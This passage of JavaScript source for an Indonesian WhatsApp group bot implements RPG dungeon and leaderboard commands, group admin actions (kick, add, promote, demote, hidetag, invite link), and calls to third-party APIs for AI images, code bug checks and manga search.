        if (item.stat?.hp) {
          const newHp = Math.min(user.maxHp, user.hp + item.stat.hp)
          updateUser(sender, { hp: newHp })
          effect = `> ⬡ HP pulih: \`${user.hp} → ${newHp}/${user.maxHp}\``
        } else if (item.stat?.exp) {
          const { leveled, newLevel } = addExp(sender, item.stat.exp)
          effect = `> ⬡ EXP: \`+${item.stat.exp}\`` + (leveled ? `\n> ⬡ Level up! Sekarang \`${newLevel}\` 🎉` : '')
        } else if (item.stat?.atk) {
          updateUser(sender, { atk: user.atk + item.stat.atk })
          effect = `> ⬡ ATK: \`${user.atk} → ${user.atk + item.stat.atk}\``
        } else if (item.stat?.def) {
          updateUser(sender, { def: user.def + item.stat.def })
          effect = `> ⬡ DEF: \`${user.def} → ${user.def + item.stat.def}\``
        } else if (itemId === 'lucky_charm') {

          effect = `> ⬡ 🍀 ʟᴜᴄᴋʏ ᴄʜᴀʀᴍ ᴀᴋᴛɪꜰ! Win rate hunt naik ke 90% untuk 5x berburu.`
        }

        await reply(sock, jid, `> 乂 *ɪᴛᴇᴍ ᴅɪɢᴜɴᴀᴋᴀɴ*\n\n╭─[ ✦ *${item.emoji} ${item.name}* ]\n${effect}\n╰─⬣`, msg)
        await reactDone()
        break
      }

      //---------------------[ DUNGEONS / DUNGEONLIST ] -----------------------\\

      case 'dungeons':
      case 'dungeonlist': {
        const user = getUser(sender)
        await sendDungeonList(sock, jid, user, allParticipants, fakeEventCombo)
        await reactDone()
        break
      }

      //---------------------[ DUNGEON ] -----------------------\\

      case 'dungeon': {
        const dungeonId = text.trim().toLowerCase()

        if (!dungeonId) {
          const user = getUser(sender)
          return sendDungeonList(sock, jid, user, allParticipants, fakeEventCombo)
        }

        const dungeon = DUNGEONS.find(d => d.id === dungeonId)
        if (!dungeon) {
          return reply(sock, jid, `> ⬣ ᴅᴜɴɢᴇᴏɴ \`${dungeonId}\` ᴛɪᴅᴀᴋ ᴀᴅᴀ.\n> ⬡ ᴘɪʟɪʜ: \`forest\` | \`cave\` | \`desert\` | \`swamp\` | \`volcano\` | \`underground\` | \`shadowland\` | \`abyss\`\n> ⬡ ʟɪʜᴀᴛ: \`${prefix}dungeons\``, msg)
        }

        const user = getUser(sender)
        const nowMs = Date.now()
        const cooldown = 10 * 60_000

        if (nowMs - (user.lastDungeon || 0) < cooldown) {
          const sisa = Math.ceil((cooldown - (nowMs - (user.lastDungeon || 0))) / 1000)
          return reply(sock, jid, `> ⬣ ᴋᴀᴍᴜ ᴍᴀꜱɪʜ ʟᴇʟᴀʜ ꜱᴇᴛᴇʟᴀʜ ᴅᴜɴɢᴇᴏɴ ꜱᴇʙᴇʟᴜᴍɴʏᴀ!\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ᴅᴀʟᴀᴍ \`${sisa} ᴅᴇᴛɪᴋ\`.`, msg)
        }

        if (user.level < dungeon.levelReq) {
          return reply(sock, jid, `> ⬣ ʟᴇᴠᴇʟ ᴋᴀᴍᴜ ᴛᴇʀʟᴀʟᴜ ʀᴇɴᴅᴀʜ!\n> ⬡ ᴅɪʙᴜᴛᴜʜᴋᴀɴ ʟᴇᴠᴇʟ \`${dungeon.levelReq}\`, ꜱᴇᴋᴀʀᴀɴɢ \`${user.level}\`\n> ⬡ ᴛᴇʀᴜꜱ \`${prefix}hunt\` ᴅᴀɴ \`${prefix}work\` ᴜɴᴛᴜᴋ ʟᴇᴠᴇʟ ᴜᴘ!`, msg)
        }

        const playerAtk = user.atk
        const playerDef = user.def
        const boss = dungeon.boss

        const dmgToPlayer = Math.max(1, boss.atk - playerDef)
        const dmgToBoss = Math.max(1, playerAtk - boss.def)

        const floorsNeeded = dungeon.floors
        const playerSurvives = Math.floor(user.hp / dmgToPlayer) >= floorsNeeded
        const bossCanDie = Math.ceil(boss.hp / dmgToBoss) <= floorsNeeded * 5

        const win = playerSurvives && bossCanDie

        const animResult = await sendAnimated(sock, jid, DUNGEON_FRAMES,
          win
            ? `> 乂 *𝗗𝗨𝗡𝗚𝗘𝗢𝗡 𝗖𝗟𝗘𝗔𝗥* 🏆\n> ⬡ ꜱᴇɢᴇʀᴀ ᴍᴇɴᴄᴀᴛᴀᴛ ʜᴀꜱɪʟ...`
            : `> 乂 *𝗗𝗘𝗙𝗘𝗔𝗧* 💀\n> ⬡ ᴋᴀᴍᴜ ᴅɪᴋᴀʟᴀʜᴋᴀɴ...`,
          msg
        )

        if (win) {
          const { leveled, newLevel } = addExp(sender, dungeon.rewards.exp)
          addGold(sender, dungeon.rewards.gold)
          updateUser(sender, {
            lastDungeon: nowMs,
            dungeonClears: (user.dungeonClears || 0) + 1
          })

          let dropText = ''
          if (Math.random() < dungeon.rewards.itemChance) {
            const droppedId = dungeon.rewards.items[Math.floor(Math.random() * dungeon.rewards.items.length)]
            const droppedItem = STORE_CATALOG.find(i => i.id === droppedId)
            addItem(sender, droppedId, 1)
            dropText = `\n│ ⬡ 🎁 ᴅʀᴏᴘ : \`${droppedItem?.name || droppedId}\``
          }

          const dungeonImgWin = await renderRpgCard({
            theme: 'victory',
            emoji: boss.emoji,
            title: '𝗗𝗨𝗡𝗚𝗘𝗢𝗡 𝗖𝗟𝗘𝗔𝗥!',
            subtitle: dungeon.name,
            lines: [
              { label: 'BOSS', value: boss.name },
              { label: 'EXP', value: `+${dungeon.rewards.exp}` },
              { label: 'GOLD', value: `+${toRupiah(dungeon.rewards.gold)}` }
            ]
          })
          await sendRpgResult(sock, jid, dungeonImgWin, `> 乂 *𝗗𝗨𝗡𝗚𝗘𝗢𝗡 𝗖𝗟𝗘𝗔𝗥* 🏆\n\n╭─[ ✦ *${dungeon.name}* ]\n│ ⬡ ʙᴏꜱꜱ : ${boss.emoji} ${boss.name}\n│ ⬡ ꜱᴛᴀᴛᴜꜱ : \`DEFEATED\`\n│ ⬡ ᴇxᴘ : \`+${dungeon.rewards.exp}\`\n│ ⬡ ɢᴏʟᴅ : \`+${toRupiah(dungeon.rewards.gold)}\`${dropText}${leveled ? `\n│ ⬡ 🎉 ʟᴇᴠᴇʟ ᴜᴘ! → \`${newLevel}\`` : ''}\n╰─⬣`, `🏆 ${dungeon.name} — ᴄʟᴇᴀʀ!`, `DUNGEON-${dungeon.id.toUpperCase()}`, msg)
        } else {
          const hpLost = Math.min(user.hp - 1, dmgToPlayer * floorsNeeded)
          const newHp = Math.max(1, user.hp - hpLost)
          updateUser(sender, { lastDungeon: nowMs, hp: newHp, losses: user.losses + 1 })

          const dungeonImgLose = await renderRpgCard({
            theme: 'defeat',
            emoji: boss.emoji,
            title: '𝗗𝗘𝗙𝗘𝗔𝗧𝗘𝗗...',
            subtitle: dungeon.name,
            lines: [
              { label: 'BOSS', value: boss.name },
              { label: 'HP TERSISA', value: `${newHp}/${user.maxHp}` }
            ]
          })
          await sendRpgResult(sock, jid, dungeonImgLose, `> 乂 *𝗗𝗘𝗙𝗘𝗔𝗧* 💀\n\n╭─[ ✦ *${dungeon.name}* ]\n│ ⬡ ʙᴏꜱꜱ : ${boss.emoji} ${boss.name} ᴛᴇʀʟᴀʟᴜ ᴋᴜᴀᴛ!\n│ ⬡ ʜᴘ ᴛᴇʀꜱɪꜱᴀ : \`${newHp}/${user.maxHp}\`\n│ ⬡ ᴛɪᴘꜱ : ᴛɪɴɢᴋᴀᴛᴋᴀɴ ATK/DEF ᴅɪ \`${prefix}store\`\n╰─⬣`, `💀 ${boss.emoji} ${boss.name} — ᴅᴇꜰᴇᴀᴛᴇᴅ ʏᴏᴜ!`, 'DUNGEON-FAIL', msg)
        }
        await reactDone()
        break
      }

      //---------------------[ LEADERBOARD / LB ] -----------------------\\

      case 'leaderboard':
      case 'lb': {
        const lb = getLeaderboard()
        const medals = ['🥇', '🥈', '🥉']
        const lbLines = lb.slice(0, 4).map((u, i) => ({
          label: `${medals[i] || '#' + (i + 1)} ${u.jid.split('@')[0]}`,
          value: `Lv.${u.level} 🏆${u.dungeonClears || 0}`
        }))
        const lbCanvas = await renderRpgCard({
          theme: 'victory',
          emoji: '🏆',
          title: '𝗟𝗘𝗔𝗗𝗘𝗥𝗕𝗢𝗔𝗥𝗗',
          subtitle: 'TOP RPG PLAYERS',
          lines: lbLines
        })
        let captionLb = '> 乂 *ᴛᴏᴘ-ᴘʟᴀʏᴇʀ*\n\n╭─[ ✦ *ʀᴀɴᴋɪɴɢ* ]\n'
        lb.forEach((u, i) => {
          const medal = medals[i] || `[ ${i + 1} ]`
          captionLb += `│ ⬡ ${medal} ${u.jid.split('@')[0]} — ʟᴠ.\`${u.level}\` 🏆\`${u.dungeonClears || 0}\`\n`
        })
        captionLb += '╰─⬣'
        await sock.sendMessage(jid, {
          image: lbCanvas,
          caption: captionLb,
          offerText: '🏆 ᴛᴏᴘ ʀᴘɢ ᴘʟᴀʏᴇʀꜱ',
          offerCode: 'ELYNN-LB',
          offerUrl: 'https://elynn.my.id',
          offerExpiration: Date.now() + 86400000,
          nativeFlow: []
        }, { quoted: msg })
        await reactDone()
        break
      }

      //---------------------[ KICK ] -----------------------\\

      case 'kick': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        const groupInfoKick = await getGroupAdminInfo(sock, jid, sender, msg)
        if (!groupInfoKick) return reply(sock, jid, msgText.failGroupData, msg)
        if (!groupInfoKick.isSenderAdmin && !isOwnerMsg) return reply(sock, jid, msgText.notAdmin, msg)
        if (!groupInfoKick.isBotAdmin) return reply(sock, jid, msgText.botNotAdmin, msg)
        const targetKick = await getTargetJid(sock, msg)
        if (!targetKick) return reply(sock, jid, '> ⬣ ᴛᴀɢ ᴀᴛᴀᴜ ʀᴇᴘʟʏ ᴏʀᴀɴɢ ʏᴀɴɢ ᴍᴀᴜ ɢᴡ ᴛᴇɴᴅᴀɴɢ', msg)
        const participantKick = await findGroupParticipant(sock, groupInfoKick.participants, targetKick)
        if (!participantKick) return reply(sock, jid, '> ⬣ ᴛᴀʀɢᴇᴛ ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴅɪ ɢʀᴜᴘ.', msg)
        const actionJidKick = participantKick.id || participantKick.lid || participantKick.phoneNumber || targetKick
        try {
          await sock.groupParticipantsUpdate(jid, [actionJidKick], 'remove')
          await reply(sock, jid, `> 乂 *ᴋɪᴄᴋ*\n\n╭─[ ✦ *ꜱᴜᴄᴄᴇꜱꜱ* ]\n│ ⬡ ᴛᴀʀɢᴇᴛ : @${targetKick.split('@')[0]}\n│ ⬡ ꜱᴛᴀᴛᴜꜱ : \`ᴍᴀᴍᴘᴜꜱ ʟᴜ ɢᴡ ᴋɪᴄᴋ ᴋᴏɴᴛʟ\`\n╰─⬣`, msg)
        } catch (err) {
          await reply(sock, jid, `> ⬣ ɢᴡ ɢᴀɢᴀʟ ɴᴇɴᴅᴀɴɢ ᴅɪᴀ: ${err.message}`, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ ADD ] -----------------------\\

      case 'add': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        const groupInfoAdd = await getGroupAdminInfo(sock, jid, sender, msg)
        if (!groupInfoAdd) return reply(sock, jid, msgText.failGroupData, msg)
        if (!groupInfoAdd.isSenderAdmin && !isOwnerMsg) return reply(sock, jid, msgText.notAdmin, msg)
        if (!groupInfoAdd.isBotAdmin) return reply(sock, jid, msgText.botNotAdmin, msg)
        const numberAdd = (text || '').replace(/[^0-9]/g, '')
        if (!numberAdd) return reply(sock, jid, `> ⬣ ᴍᴀꜱᴜᴋɪɴ ɴᴏᴍᴏʀ ʏᴀɴɢ ᴍᴀᴜ ᴅɪᴛᴀᴍʙᴀʜɪɴ\n> ⬡ ᴄᴏɴᴛᴏʜ : \`${prefix}add 628123456789\``, msg)
        try {
          const targetAddJid = `${numberAdd}@s.whatsapp.net`
          await sock.groupParticipantsUpdate(jid, [targetAddJid], 'add')
          await reply(sock, jid, `> 乂 *ᴀᴅᴅ*\n\n╭─[ ✦ *ꜱᴜᴄᴄᴇꜱꜱ* ]\n│ ⬡ ɴᴏᴍᴏʀ : ${numberAdd}\n│ ⬡ ꜱᴛᴀᴛᴜꜱ : \`ᴜᴅᴀʜ ɢᴡ ᴍᴀꜱᴜᴋɪɴ\`\n╰─⬣`, msg)
        } catch (err) {
          await reply(sock, jid, `> ⬣ ɢᴡ ɢᴀɢᴀʟ ᴍᴀꜱᴜᴋɪɴ ᴅɪᴀ: ${err.message}`, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ PROMOTE ] -----------------------\\

      case 'promote': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        const groupInfoPromote = await getGroupAdminInfo(sock, jid, sender, msg)
        if (!groupInfoPromote) return reply(sock, jid, msgText.failGroupData, msg)
        if (!groupInfoPromote.isSenderAdmin && !isOwnerMsg) return reply(sock, jid, msgText.notAdmin, msg)
        if (!groupInfoPromote.isBotAdmin) return reply(sock, jid, msgText.botNotAdmin, msg)
        const targetPromote = await getTargetJid(sock, msg)
        if (!targetPromote) return reply(sock, jid, '> ⬣ ᴛᴀɢ ᴀᴛᴀᴜ ʀᴇᴘʟʏ ʏᴀɴɢ ᴍᴀᴜ ᴅɪᴊᴀᴅɪᴋᴀɴ ᴀᴅᴍɪɴ', msg)
        const participantPromote = await findGroupParticipant(sock, groupInfoPromote.participants, targetPromote)
        if (!participantPromote) return reply(sock, jid, '> ⬣ ᴛᴀʀɢᴇᴛ ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴅɪ ɢʀᴜᴘ.', msg)
        const actionJidPromote = participantPromote.id || participantPromote.lid || participantPromote.phoneNumber || targetPromote
        try {
          await sock.groupParticipantsUpdate(jid, [actionJidPromote], 'promote')
          await reply(sock, jid, `> 乂 *ᴘʀᴏᴍᴏᴛᴇ*\n\n╭─[ ✦ *ꜱᴜᴄᴄᴇꜱꜱ* ]\n│ ⬡ ᴛᴀʀɢᴇᴛ : @${targetPromote.split('@')[0]}\n│ ⬡ ꜱᴛᴀᴛᴜꜱ : \`ᴜᴅᴀʜ ɢᴡ ᴊᴀᴅɪɪɴ ᴀᴅᴍɪɴ\`\n╰─⬣`, msg)
        } catch (err) {
          await reply(sock, jid, `> ⬣ ɢᴡ ɢᴀɢᴀʟ ɴᴀɪᴋɪɴ ᴊᴀʙᴀᴛᴀɴ: ${err.message}`, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ DEMOTE ] -----------------------\\

      case 'demote': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        const groupInfoDemote = await getGroupAdminInfo(sock, jid, sender, msg)
        if (!groupInfoDemote) return reply(sock, jid, msgText.failGroupData, msg)
        if (!groupInfoDemote.isSenderAdmin && !isOwnerMsg) return reply(sock, jid, msgText.notAdmin, msg)
        if (!groupInfoDemote.isBotAdmin) return reply(sock, jid, msgText.botNotAdmin, msg)
        const targetDemote = await getTargetJid(sock, msg)
        if (!targetDemote) return reply(sock, jid, '> ⬣ ᴛᴀɢ ᴀᴛᴀᴜ ʀᴇᴘʟʏ ʏᴀɴɢ ᴍᴀᴜ ɢᴡ ᴛᴜʀᴜɴɪɴ ᴊᴀʙᴀᴛᴀɴɴʏᴀ', msg)
        const participantDemote = await findGroupParticipant(sock, groupInfoDemote.participants, targetDemote)
        if (!participantDemote) return reply(sock, jid, '> ⬣ ᴛᴀʀɢᴇᴛ ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴅɪ ɢʀᴜᴘ.', msg)
        const actionJidDemote = participantDemote.id || participantDemote.lid || participantDemote.phoneNumber || targetDemote
        try {
          await sock.groupParticipantsUpdate(jid, [actionJidDemote], 'demote')
          await reply(sock, jid, `> 乂 *ᴅᴇᴍᴏᴛᴇ*\n\n╭─[ ✦ *ꜱᴜᴄᴄᴇꜱꜱ* ]\n│ ⬡ ᴛᴀʀɢᴇᴛ : @${targetDemote.split('@')[0]}\n│ ⬡ ꜱᴛᴀᴛᴜꜱ : \`ᴍᴀᴍᴘᴜꜱ ɢᴡ ᴛᴜʀᴜɴɪɴ\`\n╰─⬣`, msg)
        } catch (err) {
          await reply(sock, jid, `> ⬣ ɢᴡ ɢᴀɢᴀʟ ɴᴜʀᴜɴɪɴ ᴊᴀʙᴀᴛᴀɴ: ${err.message}`, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ HIDETAG ] -----------------------\\

      case 'hidetag': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        const groupInfoHidetag = await getGroupAdminInfo(sock, jid, sender, msg)
        if (!groupInfoHidetag) return reply(sock, jid, msgText.failGroupData, msg)
        if (!groupInfoHidetag.isSenderAdmin && !isOwnerMsg) return reply(sock, jid, msgText.notAdmin, msg)
        const hidetagText = text || '\u200b'
        await sock.sendMessage(jid, {
          text: hidetagText,
          contextInfo: { mentionedJid: getParticipantMentionJids(groupInfoHidetag.participants) }
        }, { quoted: msg })
        await reactDone()
        break
      }

      //---------------------[ LINKGROUP ] -----------------------\\

      case 'linkgroup': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        const groupInfoLink = await getGroupAdminInfo(sock, jid, sender, msg)
        if (!groupInfoLink) return reply(sock, jid, msgText.failGroupData, msg)
        if (!groupInfoLink.isSenderAdmin && !isOwnerMsg) return reply(sock, jid, msgText.notAdmin, msg)
        if (!groupInfoLink.isBotAdmin) return reply(sock, jid, msgText.botNotAdmin, msg)
        try {
          const inviteCode = await sock.groupInviteCode(jid)
          const linknya = `https://chat.whatsapp.com/${inviteCode}`
          await sock.sendMessage(jid, {
            text: `> 乂 *ʟɪɴᴋɢʀᴏᴜᴘ*\n\n╭─[ ✦ *ʟɪɴᴋ* ]\n│ ⬡ ᴜʀʟ : ${linknya}\n╰─⬣\n\n> ɴɪʜ ʟɪɴᴋɴʏᴀ, ᴊᴀɴɢᴀɴ ꜱᴇʙᴀʀ ꜱᴇᴍʙᴀʀᴀɴɢᴀɴ`,
            nativeFlow: [{ text: 'ᴄᴏᴘʏ ʟɪɴᴋ ɢʀᴜᴘ', copy: linknya }]
          }, { quoted: msg })
        } catch (err) {
          await reply(sock, jid, `> ⬣ ɢᴡ ɢᴀɢᴀʟ ɴɢᴀᴍʙɪʟ ʟɪɴᴋ ɢʀᴜᴘ: ${err.message}`, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ FLUX ] -----------------------\\

      case 'flux': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴘʀᴏᴍᴘᴛ ɢᴀᴍʙᴀʀ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪʙᴜᴀᴛ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `. do_not_use_flux ᴋᴏᴛᴀ ᴄʏʙᴇʀᴘᴜɴᴋ ᴅᴇɴɢᴀɴ ʟᴀᴍᴘᴜ ɴᴇᴏɴ`', msg)
        try {
          const imageUrl = `https://api.cuki.biz.id/api/ai/image/flux?apikey=${cukiApiKey}&prompt=${encodeURIComponent(text)}&ratio=1%3A1`
          await sendImage(sock, jid, imageUrl, `> ⬡ ɴɪʜ ɢᴀᴍʙᴀʀ ʏᴀɴɢ ʟᴜ ᴍɪɴᴛᴀ`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ MAGICIMAGE / MAGIC ] -----------------------\\

      case 'magicimage':
      case 'magic': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴘʀᴏᴍᴘᴛ ɢᴀᴍʙᴀʀ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪʙᴜᴀᴛ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴍᴀɢɪᴄ ʙᴜᴀᴛᴋᴀɴ ꜰᴏᴛᴏ ᴄᴇᴡᴇ`', msg)
        try {
          const imageUrl = `https://api.cuki.biz.id/api/ai/image/magic?apikey=${cukiApiKey}&prompt=${encodeURIComponent(text)}`
          await sendImage(sock, jid, imageUrl, `> ⬡ ɴɪʜ ɢᴀᴍʙᴀʀɴʏᴀ ᴜᴅᴀʜ ɢᴡ ʙᴜᴀᴛɪɴ`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

            //---------------------[ CARIBUG ] -----------------------\\

            case 'caribug': {
        const quotedMsg = msg.message?.extendedTextMessage?.contextInfo?.quotedMessage
        const quotedText = quotedMsg ? (quotedMsg.conversation || quotedMsg.extendedTextMessage?.text || quotedMsg.imageMessage?.caption || quotedMsg.videoMessage?.caption || '') : ''
        const codeInput = text || quotedText
        if (!codeInput) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴋᴏᴅᴇ ᴀᴛᴀᴜ ʀᴇᴘʟʏ ᴘᴇꜱᴀɴ ʙᴇʀɪꜱɪ ᴋᴏᴅᴇ ʏᴀɴɢ ᴍᴀᴜ ᴅɪᴄᴇᴋ.', msg)
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/aicode/caribug?apikey=${cukiApiKey}&code=${encodeURIComponent(codeInput)}`)
          const data = response?.data?.data
          if (response?.data && response.data.statusCode === 200 && response.data.success && data) {
            const meta = data.metadata || {}
            const fixedCode = data.codeAnalysis?.fixed?.code
            const bugSummary = data.bugsFound?.summary
            const detectedLang = meta.detectedLanguage || 'text'
            const severity = meta.severityInfo || {}
            let bugText = `> 乂 *ᴄᴀʀɪ ʙᴜɢ\n\n`
            bugText += `╭─[ ✦ *ᴍᴇᴛᴀᴅᴀᴛᴀ* ]\n`
            bugText += `│ ⬡ ᴊᴜᴅᴜʟ : ${meta.title || '-'}\n`
            bugText += `│ ⬡ ʙᴀʜᴀꜱᴀ : \`${detectedLang}\`\n`
            bugText += `│ ⬡ ꜱᴇᴠᴇʀɪᴛʏ : \`${severity.icon || '⬡'} ${severity.level || '-'}\` (${severity.description || '-'})\n`
            bugText += `╰─⬣\n\n`
            bugText += `╭─[ ✦ *ʙᴜɢꜱ ꜰᴏᴜɴᴅ* ]\n│ ${(bugSummary || 'ᴛɪᴅᴀᴋ ᴀᴅᴀ ʀɪɴɢᴋᴀꜱᴀɴ ᴅᴀʀɪ API.').split('\n').join('\n│ ')}\n╰─⬣\n\n`
            if (fixedCode) {
              bugText += `╭─[ ✦ *ꜰɪxᴇᴅ ᴄᴏᴅᴇ* ]\n\`\`\`${detectedLang.toLowerCase()}\n${fixedCode}\n\`\`\`\n╰─⬣`
            } else {
              bugText += `╭─[ ✦ *ꜰɪxᴇᴅ ᴄᴏᴅᴇ* ]\n│ API ᴛɪᴅᴀᴋ ᴍᴇɴɢᴇᴍʙᴀʟɪᴋᴀɴ ᴋᴏᴅᴇ ʜᴀꜱɪʟ ᴘᴇʀʙᴀɪᴋᴀɴ.\n╰─⬣`
            }
            await reply(sock, jid, bugText, msg)
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ MALMANGA / MANGANIME ] -----------------------\\

      case 'malmanga':
      case 'manganime': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ǫᴜᴇʀʏ ᴍᴀɴɢᴀ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴄᴀʀɪ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴍᴀʟᴍᴀɴɢᴀ ᴏɴᴇ ᴘɪᴇᴄᴇ`', msg)
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/anime/myanimelist-manga?apikey=${cukiApiKey}&query=${encodeURIComponent(text)}`)
          if (response.data && response.data.statusCode === 200) {
            const resData = response.data.results
            const cleanTitle = (resData.title || '').split('\n')[0].trim()
            const statsKeys = ['Score', 'Ranked', 'Popularity', 'Members', 'Favorites']
            const infoFields = (resData.info || []).filter(inf => !statsKeys.includes(inf.type))
            const statsFields = (resData.info || []).filter(inf => statsKeys.includes(inf.type))
            let infoText = `> 乂 *ᴍʏᴀɴɪᴍᴇʟɪꜱᴛ\n\n`
            if (infoFields.length) {
              infoText += `╭┈➤ ɪɴꜰᴏʀᴍᴀꜱɪ\n`
              infoFields.forEach(inf => {
                infoText += `┊ ⊳ *${inf.type}* ➭ ${inf.result}\n`
              })
              infoText += `┊\n`
            }
            if (statsFields.length) {
              infoText += `├┈➤ ꜱᴛᴀᴛɪꜱᴛɪᴋ\n`
              statsFields.forEach(inf => {
                const val = inf.type === 'Score' ? (parseFloat(inf.result) || inf.result) : inf.result
                infoText += `┊ ⊳ *${inf.type}* ➭ ${val}\n`
              })
              infoText += `┊\n`
            }
            if (resData.synopsis) {
              infoText += `╰┈➤ ꜱʏɴᴏᴘꜱɪꜱ\n  ${resData.synopsis.split('\n').join('\n  ')}`
            } else {
              infoText = infoText.replace(/┊\n$/, '').replace(/├┈➤[^\n]*\n(┊[^\n]*\n)*┊\n$/, s => s.replace(/├┈/, '╰┈'))
            }
            let dynamicHeader = null
            try {
              const mediaObj = await prepareWAMessageMedia(
                { image: { url: resData.image } },
                { upload: sock.waUploadToServer }
              )
              if (mediaObj && mediaObj.imageMessage) {
                dynamicHeader = {
                  title: '',
                  subtitle: '',
                  hasMediaAttachment: true,
                  imageMessage: mediaObj.imageMessage
                }
              }
            } catch (e) {}
            const interactiveManga = {
              body: { text: infoText },
              footer: { text: `✦ 𝗠𝗬𝗔𝗡𝗜𝗠𝗘𝗟𝗜𝗦𝗧 𝗦𝗘𝗔𝗥𝗖𝗛` },
              ...(dynamicHeader ? { header: dynamicHeader } : {}),
              nativeFlowMessage: {
                buttons: [
                  {
                    name: 'cta_url',
                    buttonParamsJson: JSON.stringify({
                      display_text: `𝗟𝗜𝗛𝗔𝗧 𝗗𝗜 𝗠𝗔𝗟`,
                      url: resData.url,
                      merchant_url: resData.url
                    })
                  }
                ]
              }
            }
            const msgManga = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: interactiveManga
                }
              }
            }, { quoted: fakeEventCombo, userJid: sock.user.jid })
            await sock.relayMessage(jid, msgManga.message, { messageId: msgManga.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ AN1 / APKSRH ] -----------------------\\

      case 'an1':
      case 'apksrh': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ɴᴀᴍᴀ ᴀᴘʟɪᴋᴀꜱɪ / ɢᴀᴍᴇ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴄᴀʀɪ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴀɴ1 ᴍɪɴᴇᴄʀᴀꜰᴛ`', msg)
        try {
